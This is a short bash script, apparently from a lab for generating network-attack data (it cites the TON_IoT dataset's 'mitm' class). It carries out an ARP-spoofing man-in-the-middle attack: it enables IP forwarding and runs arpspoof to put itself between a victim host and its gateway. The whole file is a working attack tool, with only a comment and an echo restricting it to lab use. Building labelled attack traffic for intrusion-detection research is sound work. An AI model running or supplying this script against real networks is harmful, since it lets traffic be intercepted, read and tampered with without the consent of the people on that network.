#!/usr/bin/env bash
# ARP-spoof MITM (TON_IoT: mitm). Authorised lab networks only.
set -euo pipefail
VICTIM="${1:?usage: run_mitm.sh <victim-ip> <gateway-ip> <iface>}"
GATEWAY="${2:?}"; IFACE="${3:?}"
echo "[attack_lab] ARP spoofing ${VICTIM} <-> ${GATEWAY} on ${IFACE}. Lab only."
command -v arpspoof >/dev/null || { echo "install dsniff (arpspoof)"; exit 1; }
sysctl -w net.ipv4.ip_forward=1
arpspoof -i "${IFACE}" -t "${VICTIM}" "${GATEWAY}"
